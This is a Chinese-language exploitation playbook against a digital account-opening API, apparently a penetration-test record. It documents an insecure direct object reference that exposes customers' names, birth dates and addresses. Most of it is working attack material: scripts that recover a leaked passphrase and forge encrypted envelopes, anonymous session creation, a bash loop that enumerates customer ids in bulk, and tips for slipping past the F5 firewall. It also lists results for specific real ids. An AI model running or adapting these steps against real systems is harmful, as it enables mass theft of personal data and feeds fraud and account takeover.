# hacetecliente 数字开户 `/personas/{id_persona}` 越权读取客户 PII

实测目标：`https://<TARGET_HOST>/onboarding/api/v1.0/personas/{id_persona}`
（数字开户 onboarding SPA，前置 F5 BIG-IP ASM）

## 0. 漏洞本质（含对旧结论的勘误）

- 服务端的**会话有效性**有校验：`session-id` 必须是后端真实存在的会话，否则
  `500 {"detalle":"No se encontró sesión para el token indicado."}`。
  > 勘误：早期版本记录过「任意非空字符串（如 `a`）都能 200」，实测不成立，已删除该判据。
- 但这个真实会话**可以被任何人匿名免费创建**：`POST /onboarding/api/v1.0/consulta-oferta`
  用一条信封加密的合成 DNI/邮箱/手机号即可换到 `id_session`，无需账号、Cookie、短信验证。
- 服务端**从不校验会话与 `id_persona` 的归属绑定**：拿到任一有效会话后，把 URL 里的
  `id_persona` 换成任意客户 id，均返回该客户的完整资料。
- 响应体是 AES-CBC 信封，但口令 `leds` 明写在匿名可读的
  `/onboarding/assets/environment-specific-settings/settings.json` 里，离线即可解密；
  **加密层不是访问边界**。

一句话：访问门槛 = 「持有一个可免费匿名领取的会话」+「目标 id 由 URL 决定」，两者之间没有绑定。

## 1. 前置条件

- 目标公网可达，无需任何账号 / Cookie / OAuth。
- 前端配置匿名可读：`/onboarding/assets/environment-specific-settings/settings.json`（含 `leds`）。
- `curl`（OpenSSL 后端）；F5 会按 TLS 指纹重置 python/urllib 客户端，**发请求只用 curl**。
- `python3` + `cryptography` 仅用于本地加解密。
- 全程 `--noproxy '*'`；限速 ≥1s/请求。

## 2. 取口令 \u0026 准备加解密

```bash
curl -sS --noproxy '*' \
  "https://<TARGET_HOST>/onboarding/assets/environment-specific-settings/settings.json" \
  -o settings.json
# 判据：200 / 约 1.2KB JSON，键含 leds / backendUrl / facePhi... / apiKey
LEDS=$(python3 -c "import json;print(json.load(open('settings.json'))['leds'])")
```

信封格式 = `IV 的 32 位 hex` + `base64(AES-256-CBC-PKCS7(key, 明文))`，`key = SHA-256(leds)`。

```python
# dec.py —— 递归解密响应中的信封字段：python3 dec.py "<leds>" resp.json
import hashlib, base64, json, sys
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import padding

KEY = hashlib.sha256(sys.argv[1].encode()).digest()
def dec(v):
    iv = bytes.fromhex(v[:32]); ct = base64.b64decode(v[32:])
    d = Cipher(algorithms.AES(KEY), modes.CBC(iv)).decryptor()
    out = d.update(ct) + d.finalize()
    u = padding.PKCS7(128).unpadder()
    return (u.update(out) + u.finalize()).decode()

def walk(o, pre=""):
    if isinstance(o, dict):
        for k, v in o.items(): walk(v, pre + "." + k)
    elif isinstance(o, list):
        for i, v in enumerate(o): walk(v, pre + f"[{i}]")
    else:
        s = str(o)
        try:
            if len(s) > 32 and all(c in "0123456789abcdef" for c in s[:32].lower()):
                print(pre, "=", dec(s))
        except Exception:
            pass

walk(json.load(open(sys.argv[2])))
```

```python
# enc.py —— 加密单个字段：python3 enc.py "<leds>" "31555001"
import hashlib, base64, os, sys
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import padding

PASS = sys.argv[1]
def enc(v):
    key = hashlib.sha256(PASS.encode()).digest()
    iv = os.urandom(16)
    p = padding.PKCS7(128).padder()
    d = p.update(v.encode()) + p.finalize()
    e = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
    return iv.hex() + base64.b64encode(e.update(d) + e.finalize()).decode()

print(enc(sys.argv[2]))
```

## 3. 第一步：匿名免费换一个真实会话

```bash
SID=$(python3 -c 'import uuid;print(uuid.uuid4())')
DNI_ENC=$(python3 enc.py "$LEDS" "31555001")              # 合成 DNI，不要求真实
MAIL_ENC=$(python3 enc.py "$LEDS" "zz.syn31555@example.com")
TEL_ENC=$(python3 enc.py "$LEDS" "1100000000")

curl -sS --noproxy '*' -i -X POST \
  "https://<TARGET_HOST>/onboarding/api/v1.0/consulta-oferta?canal=autogestion&deal=9999" \
  -H 'Content-Type: application/json' \
  -H "session-id: $SID" \
  --data-binary "{\"numero_documento\":\"$DNI_ENC\",\"email\":\"$MAIL_ENC\",\"telefono\":{\"numero\":\"$TEL_ENC\"}}" \
  -o co.out
```

判据：`HTTP 200`，JSON 业务体含 `id_session`（实测 1826220），`id_persona` 解密后是**本次 lead 自己**
的 id（实测 20512374）——说明会话确实存在且绑定到"我"，但下一步证明它照样能读别人的。

## 4. 第二步：保持同一 session-id，换路径 id 越权读

```bash
curl -sS --noproxy '*' -i -H "session-id: $SID" \
  "https://<TARGET_HOST>/onboarding/api/v1.0/personas/<OTHER_ID_PERSONA>" -o p.out
python3 dec.py "$LEDS" p.out      # 注意：-i 会把 header 混进文件，建议 -o 前先去掉 -i 或单独 -D
```

实测回显：`200 OK` / `application/json` / 约 1.1KB 信封 JSON：

```json
{"id_persona":"<hex>...==","nombre_completo":"<hex>...==",
 "pais_nacimiento":"<hex>...==","fecha_nacimiento":"<hex>...==",
 "estado_civil":"<hex>...==","domicilio":{"calle":"<hex>...==", ...}}
```

解密后可得：真实姓名、出生日期、街道门牌、省市邮编。

同一会话连续读 5 个互不相关 id 的实测（全部 200，全部解出真实 PII）：

| id_persona | 状态/长度 | 解密结果 |
|---|---|---|
| 13007904 | 200 / 1099B | 姓名 + 1980-09-09 + 街道门牌 + Buenos Aires |
| 13000011 | 200 / 1079B | 姓名 + 1954-05-11 + 街道门牌 |
| 7 | 200 / 1139B | 姓名 + 1969-12-12 |
| 13007931 | 200 / 1099B | 姓名 + 1981-02-26 |
| 13007936 | 200 / 1163B | 姓名 + 1980-07-23 |

## 5. 真假分叉（必须做，否则会误判）

| 请求 | 回显 | 结论 |
|---|---|---|
| 不带 `session-id` | `400 Bad Request`，`Content-Length: 0` | header 是硬门槛 |
| `session-id:` 为空值 | `400`，0B | 空值不算 |
| `session-id: a`（任意字符串） | `500` `{"detalle":"No se encontró sesión para el token indicado."}` | **会话必须真实存在** |
| 有效会话 + 不存在的目标 id（如 990000123） | `500` | 目标 id 也需存在，不是软 404 |
| 有效会话 + 存在的他人 id | `200` + 可解密信封 | 越权成立 |

结论：200 不是软 404；判定的关键是「用自己匿名领的会话读到了别人的 PII」。

## 6. 批量枚举判据

- `id_persona` 为低值、连续、稠密的自增整数（本例个位数 id 即有真实记录）。
- 同一有效会话读任意存在 id → `200` + 可解出完整 PII。
- 以「能否解密出业务字段」为最终真判据，不要只按状态码判定。

```bash
for i in $(seq <START> <END>); do
  curl -sS --noproxy '*' -H "session-id: $SID" \
    -o "r_$i.json" -w "$i %{http_code} %{size_download}\n" \
    "https://<TARGET_HOST>/onboarding/api/v1.0/personas/$i"
  sleep 1
done
```

## 7. 失败排查

| 现象 | 原因 |
|---|---|
| `500`「No se encontró sesión para el token indicado」 | 没先建会话 / 会话已过期 / `session-id` 是随便编的字符串。走第 3 节先换一个真实会话 |
| `500` 且目标 id 很大或很怪 | 该 `id_persona` 不存在；先用已知存在的 id 做阳性对照 |
| `400` 且 0B | 缺 `session-id` 头或 header 值为空 |
| 9819B `text/html`「Solicitud Rechazada」 | F5 ASM 按 URL×方法拦截，不是 404；换方法/UA 或换时段 |
| 解密 BadPadding | 用 `leds` 原值当 key（必须 SHA-256）、IV 非 32 位 hex、密文非 PKCS7 |
| 连接被重置 / 拿到代理页 | 缺 `--noproxy '*'`，或客户端 TLS 指纹被 F5 拦（改用 curl） |

## 8. 影响

- 匿名者可批量读取全库客户的姓名、生日、完整住址等 PII，构成大规模个人信息泄露。
- `leds` 信封机制使"加密"不构成任何访问控制，匿名者可构造服务端认可的报文。
- 可作为社工 / 撞库 / 账户接管的输入（姓名 + 生日 + 住址 + DNI）。